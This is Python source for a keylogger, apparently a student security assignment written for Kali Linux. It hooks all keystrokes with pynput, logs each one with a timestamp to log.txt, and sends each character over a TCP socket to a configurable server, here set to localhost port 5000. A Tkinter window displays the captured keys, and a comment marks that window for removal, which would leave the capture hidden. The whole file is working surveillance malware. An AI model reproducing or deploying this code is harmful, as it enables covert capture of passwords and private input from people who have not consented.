#!/usr/bin/env python3
"""
Trabajo Practico N2 - Keylogger
Sistema Operativo: Kali Linux
Lenguaje de programacion: Python
Alumnos: Daiana Romero, Nicolas Rodriguez
"""

import threading
import queue
import time
from datetime import datetime
import os
import tkinter as tk
from tkinter import messagebox, scrolledtext
from pynput import keyboard
import socket
import json

# Configuración
SERVER_HOST = "127.0.0.1"
SERVER_PORT = 5000

# Cola para comunicar eventos desde el listener al hilo principal
event_q = queue.Queue()

class Server:
    def __init__(self):
        self.host = SERVER_HOST
        self.port = SERVER_PORT
        self.sock = None

    def start_socket(self):
        try:
            self.sock = socket.create_connection((self.host, self.port), timeout=5)
            return True
        except Exception as e:
            print("No se pudo conectar al servidor:", e)
            self.sock = None
            return False

    def close_socket(self):
        if self.sock:
            try:
                self.sock.close()
            except:
                pass
            self.sock = None

    def send_payload(self, payload):
        if not self.sock and not self.start_socket():
            return
        try:
            data = (json.dumps(payload, ensure_ascii=False) + "\n").encode("utf-8")
            self.sock.sendall(data)
        except Exception as e:
            print("Error enviando payload:", e)
            self.close_socket()

class KeyLogger:
    def __init__(self, root):

        self.root = root
        self.root.title("KeyLogger")
        self.root.geometry("480x480")
        
        self.logfile = os.path.abspath("log.txt")
        self.listening = False
        self.listener = None
        self.stop_flag = threading.Event()

        # Interfaz
        top = tk.Frame(root)
        top.pack(fill="x", padx=8, pady=6)

        self.status_label = tk.Label(root, text=f"Archivo de log: {self.logfile}")
        self.status_label.pack(fill="x", padx=8, pady=(0,6))

        # Area de texto
        self.text_area = scrolledtext.ScrolledText(root, wrap="word", height=18)
        self.text_area.pack(expand=True, fill="both", padx=8, pady=(0,8))

        self.server = Server()

        self.root.after(500, self.periodic_update)
        self.root.after(200, self.start)

    #Intentar unificar start y start_listening
    def start(self):
        try:
            with open(self.logfile, "a", encoding="utf-8") as f:
                f.write(f"\n--- INICIO: {datetime.now().isoformat()} ---\n")
        except Exception as e:
            messagebox.showerror("Error", f"No se pudo escribir en el archivo de log:\n{e}")
            return
        # Iniciar listener
        self.start_listening()
    
    def start_listening(self):
        if self.listening:
            return
        self.listening = True
        self.stop_flag.clear()
        # iniciar listener en hilo aparte
        t = threading.Thread(target=self._listener_thread, daemon=True)
        t.start()

    def _listener_thread(self):
        # Listener basado en pynput que coloca eventos en la cola
        def on_press(key):
            try:
                if key == keyboard.Key.esc:
                    event_q.put(("__EXIT__", "")) #Envia a la cola el mensaje de EXIT
                if hasattr(key, "char") and key.char is not None:
                    rep = key.char
                else:
                    rep = f"[{key}]"
            except Exception:
                rep = f"[{key}]"
            timestamp = datetime.now().isoformat()
            self.server.send_payload(rep) #Envia al servidor el caracter
            event_q.put((timestamp, rep)) #Envia a la cola el caracter
            try:
                with open(self.logfile, "a", encoding="utf-8") as f:
                    f.write(f"{timestamp}\t{rep}\n")
            except Exception:
                pass

        # start listener (bloqueante)
        try:
            with keyboard.Listener(on_press=on_press) as listener:
                self.listener = listener
                # permanecer hasta que se pida stop
                while not self.stop_flag.is_set():
                    time.sleep(0.1)
                # stop listener
                listener.stop()
        except Exception as e:
            event_q.put(("__ERROR__", str(e))) #Envia a la cola el mensaje de ERROR

    def stop_listening(self):
        if not self.listening:
            return
        try:
            with open(self.logfile, "a", encoding="utf-8") as f:
                f.write(f"--- FIN: {datetime.now().isoformat()} ---\n")
        except Exception:
            pass
        self.stop_flag.set()
        self.listening = False

    def process_event_queue(self):
        processed = 0
        while True:
            try:
                item = event_q.get_nowait()
            except queue.Empty:
                break
            if item[0] == "__ERROR__":
                self.text_area.insert("end", f"[ERROR LISTENER] {item[1]}\n")
                continue
            if item[0] == "__EXIT__":
                self.on_exit()
                return processed
            ts_iso, rep = item
            try:
                ts = datetime.fromisoformat(ts_iso)
            except Exception:
                ts = datetime.now()
            self.text_area.insert("end", f"{ts.strftime('%H:%M:%S')}\t{rep}\n")
            self.text_area.see("end")
        return processed

    def periodic_update(self):
        self.process_event_queue()
        self.root.after(500, self.periodic_update)

    def on_exit(self):
        if self.listening:
            self.stop_listening()
            time.sleep(0.2)
        self.root.quit()
        self.root.destroy()    

def main():
    root = tk.Tk() #Interfaz grafica (Eliminar)
    app = KeyLogger(root) #Clase principal
    root.protocol("WM_DELETE_WINDOW", app.on_exit)
    root.mainloop()

if __name__ == "__main__":
    main()
